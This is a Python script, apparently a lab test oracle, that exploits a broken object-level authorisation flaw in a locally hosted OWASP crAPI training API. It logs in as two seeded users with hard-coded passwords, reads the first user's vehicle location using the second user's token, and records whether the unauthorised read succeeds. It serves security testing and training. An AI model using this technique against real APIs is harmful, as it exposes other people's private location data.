"""Live OWASP crAPI vehicle BOLA oracle, isolated GitHub lab only.

Owners and credentials are public upstream crAPI *seeded test users*.
Do not use against production applications or arbitrary endpoints.
"""
from __future__ import annotations
import hashlib,json,os,time,urllib.request,urllib.error
from pathlib import Path
BASE="http://127.0.0.1:8888"
def call(path,token=None,data=None):
    headers={"Accept":"application/json"}
    if token:headers["Authorization"]="Bearer "+token
    if data is not None:headers["Content-Type"]="application/json"
    req=urllib.request.Request(BASE+path,data=json.dumps(data).encode() if data is not None else None,headers=headers)
    try:
        with urllib.request.urlopen(req,timeout=25) as r:return r.status,json.loads(r.read())
    except urllib.error.HTTPError as e:
        try:return e.code,json.loads(e.read())
        except json.JSONDecodeError:return e.code,{}
def login(email,pw):
    status,resp=call("/identity/api/auth/login",data={"email":email,"password":pw})
    token=resp.get("token")
    if status!=200 or not isinstance(token,str):raise RuntimeError("Cannot authenticate official seeded lab fixture "+email+" (status "+str(status)+")")
    return token
def run():
    first=("adam007@example.com","adam007!123")
    second=("pogba006@example.com","pogba006!123")
    adam=login(*first);pogba=login(*second)
    code,vehicles=call("/identity/api/v2/vehicle/vehicles",adam)
    if code!=200 or not isinstance(vehicles,list) or not vehicles:
        raise RuntimeError("Seeded Adam vehicle list absent: "+str(code))
    # Only use an ID discovered under the owner's actual authenticated session.
    ids=[v.get("uuid") or v.get("carId") for v in vehicles]
    car=next((str(i) for i in ids if i),None)
    if not car:raise RuntimeError("Cannot parse owner vehicle id")
    path="/identity/api/v2/vehicle/"+car+"/location"
    owner_code,owner_body=call(path,adam)
    other_code,other_body=call(path,pogba)
    owner_email=owner_body.get("email")
    second_email=other_body.get("email")
    record={"application":"OWASP crAPI","experiment":"live_seeded_user_BOLA","trial_id":"crapi-seeded-BOLA-v1",
      "vehicle_id_sha256":hashlib.sha256(car.encode()).hexdigest(),
      "owner_response_status":owner_code,"nonowner_response_status":other_code,
      "verified_owner_email":owner_email,
      "nonowner_returned_owner_email":second_email,
      "owner_observation":owner_body if owner_code==200 else {},
      "nonowner_observation":other_body if other_code==200 else {},
      "oracle":"inconclusive",
      "note":"Only owner and attacker credentials from official self-hosted crAPI fixture"}
    if owner_code==200 and owner_email==first[0] and other_code==200 and second_email==first[0] and owner_body.get("carId")==other_body.get("carId"):
        record["oracle"]="verified_success"
    elif owner_code==200 and other_code in (401,403,404):
        record["oracle"]="verified_failure"
    Path("crapi-evidence.json").write_text(json.dumps(record,indent=2,sort_keys=True)+"\n")
    print("CRAPI_LIVE_BOLA_ORACLE",json.dumps({k:v for k,v in record.items() if not k.endswith("observation")}),flush=True)
    if record["oracle"]=="inconclusive":
        raise RuntimeError("Independently verified BOLA outcome not established; see recorded evidence")
if __name__=="__main__":run()
